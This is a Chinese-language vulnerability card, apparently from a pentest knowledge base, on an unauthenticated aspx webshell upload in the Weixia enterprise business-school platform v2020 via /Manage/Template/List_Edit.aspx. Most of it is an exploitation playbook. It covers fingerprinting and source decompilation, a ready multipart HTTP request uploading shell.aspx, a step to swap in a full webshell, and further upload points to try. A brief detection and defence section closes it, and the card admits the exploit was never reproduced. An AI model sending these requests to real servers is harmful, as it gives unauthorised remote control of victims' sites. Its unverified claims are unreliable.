---
id: web-generic-file-upload-weixia-netschool-list-edit-saveas-aspx
title: 微厦企业商学院学习平台 List_Edit.aspx 上传 aspx GetShell：源码 SaveAs 上传处理未见校验，multipart 直接落盘脚本
type: scenario
domain: web
path: web/generic/file-upload
technique: dotnet-weixia-template-listedit-saveas-upload
aliases:
- 微厦商学院上传
- 微厦企业商学院 GetShell
- List_Edit.aspx 上传
- Song.Site.Manage.Template 上传
- SaveAs 未校验上传
tags:
- dotnet
- aspnet
- aspx
- file-upload
- webshell
- unauth
- saveas
- code-audit
cve: []
severity: high
confidence: low
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V829
  verified_at: '2026-11-15T21:07:53+08:00'
  notes: 已对照原文全文与9张截图核对：findstr /msi /c:saveas 命中 Song.Site.Manage.Template\List_Edit.cs 与图9一致，表单字段（文本 org/NSRSBH、文件 org、btn_Click）与原文一致；但原文对上传点仅文字声称『没有验证』并『成功上传aspx文件拿到权限』，无上传响应、落地路径、脚本执行截图，也未展示 SaveAs 源码与鉴权逻辑，无法确认是否真为未授权入口，confidence low 标注合理，卡内已明示该缺口。原文仅把 v2020 社区版作为源码版本，未声明受影响区间，未设 affected_versions。dedup 候选（九音/AVA/头像/双文件等 .NET 上传）产品与端点均不同，非同链。未验证点：上传成功与未授权属性均未经复现。
---

## 一句话结论

微厦企业商学院学习平台 v2020 的 `/Manage/Template/List_Edit.aspx` 在后端 `Song.Site.Manage.Template\List_Edit.cs` 中用 `SaveAs` 保存上传文件且源码中未见校验，按页面表单构造 multipart 请求、把文件字段 `org` 的内容换成 aspx 代码，即可落盘到 Web 目录并被 IIS 当脚本解析，拿到站点权限。

## 原理

- **上传点来自源码搜索**：文章在 ILSpy 导出代码后用 `findstr /msi /c:"saveas" *.*` 全局搜索，命中 `Song.Site.Manage.Template\List_Edit.cs`；该文件对应后台模板列表编辑页 `List_Edit.aspx`，其上传逻辑把上传文件直接 `SaveAs` 到服务器路径。
- **缺少校验**：原文称该上传代码“没有验证”。按上下文，此前搜索 upload 关键字找到的页面均有权限验证，而该处既未见鉴权也未见扩展名/内容白名单，因此可越过登录与类型限制直接上传脚本（原文未展示具体代码，校验缺口以原文表述为准）。
- **IIS 解析条件**：上传目录位于站点根内，IIS 对 `.aspx` 有 ASP.NET 处理程序映射；文件落地后访问即由 ASP.NET 编译执行，形成 WebShell。
- **表单结构**：`List_Edit.aspx` 页面以 `multipart/form-data` 提交，包含文本字段 `org`、`NSRSBH` 与文件字段 `org`，以及 `btn_Click` 提交按钮；构造同名文件字段即可命中保存逻辑。

## 触发条件

- 目标为微厦企业商学院学习平台 v2020（社区版源码）搭建，存在 `/Manage/Template/List_Edit.aspx`。
- 上传处理缺少鉴权与扩展名校验（原文表述；具体代码未给出）。
- 上传目录可 Web 访问，IIS 未禁止该目录执行 `.aspx`。
- 测试者能访问后台页面路径并构造 multipart 请求（原文未说明是否需要已有会话，其测试中直接构造数据包后上传成功）。

## 利用步骤

1. 指纹识别：首页源码引用 `/templates/web/netschool/corescripts/verify.js`，据此搜索开源系统并确认版权为微厦企业商学院学习平台，获取 v2020 源码。
2. 导出 ILSpy 反编译代码，执行 `findstr /msi /c:"saveas" *.*`，记录上传相关文件，其中 `Song.Site.Manage.Template\List_Edit.cs` 未见校验。
3. 访问/还原 `List_Edit.aspx` 表单，按字段构造 multipart 请求：文件字段名 `org`，附上 `NSRSBH`、`btn_Click` 等字段。
4. 文件内容为 aspx WebShell（如 `<%@ Page Language="C#" %><% Response.Write("ok"); %>`），文件名任意（如 `shell.aspx`）。
5. 请求 `POST /Manage/Template/List_Edit.aspx`，根据源码逻辑确认落盘目录，访问上传后的 aspx 验证脚本执行。
6. 替换为功能完整的 WebShell 管理端，进一步操作。

## PoC

原文给出的表单结构（目标地址示例为 `http://x:8084`）：

```html
<form id="LoginForm" action="http://x:8084/Manage/Template/List_Edit.aspx" method="post" enctype="multipart/form-data">
<div class="aspNetHidden">
<input type="text" name="org">
<input type="text" name="NSRSBH">
<input type="file" name="org">
<input type="submit" name="btn_Click" id="btn_Click">
```

按该表单整理的等价请求（`org` 同时作为普通字段与文件字段提交）：

```http
POST /Manage/Template/List_Edit.aspx HTTP/1.1
Host: target:8084
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="org"

1
------x
Content-Disposition: form-data; name="NSRSBH"

1
------x
Content-Disposition: form-data; name="org"; filename="shell.aspx"
Content-Type: application/octet-stream

<%@ Page Language="C#" %><% Response.Write("ok"); %>
------x
Content-Disposition: form-data; name="btn_Click"

------x--
```

说明：原文仅文字声称“成功上传 aspx 文件拿到权限”，未给出上传响应、落地路径或访问执行的截图，缺失的具体校验代码也未展示；实际字段/路径需按目标源码核对。

## 变体与关联

- 变体：同一产品源码中 `findstr saveas` 还命中 `Song.Site.Manage.Admin\Setup_Qrcode.cs`、`Setup_Stamp.cs`、`Song.Site.Manage.Panel\Authorization.cs`、`Song.Site.Manage.Utility\ExcelInput.cs`、`Song.Site.Manage.Utility.UploadPath\Uploading.cs`、`Song.Site.Utility\ExamFileUp.cs`，均可按同样方式审计是否有鉴权/后缀校验。
- 关联：[[code-analysis-source-audit-dotnet-aspx-path-dictionary-unauth-enum]]（同一文章的前置方法：用源码 aspx 清单批量找未授权页面）；[[code-analysis-source-audit-dotnet-mvc-ilspy-route-search]]（aspx Inherits→bin DLL、ILSpy 反编译与 SaveAs 全局搜索的通用流程）；[[web-generic-file-upload-dotnet-mvc-api-unauth-aspx-guid-path]]（另一 .NET 教学平台的未授权 aspx 上传，差异是本条入口为 WebForms 后台页且由 SaveAs 落盘）。
- 边界：若目标版本已加鉴权或扩展名白名单，需换用其它 SaveAs 命中点；上传目录被配置为禁止脚本执行时 aspx 不解析，可转向 web.config/其他利用。

## 检测与防御

- 上传处理统一做鉴权 + 扩展名白名单（按最终保存名校验），保存时重命名为固定扩展名并移出 Web 根。
- IIS 上传目录移除脚本处理程序或设置 `accessPolicy` 禁止执行；对 `Manage` 等后台目录统一鉴权与来源限制。
- 检测：multipart 请求文件字段为 `org` 且文件名为 `.aspx/.ashx/.aspx.cs`；后台目录出现新增脚本文件；`SaveAs` 调用目标位于 Web 根。
- 源码审计：对 `SaveAs`/`File.Save` 命中点逐个回溯鉴权与后缀校验，避免只看 upload 关键字漏掉未命名的上传处理。
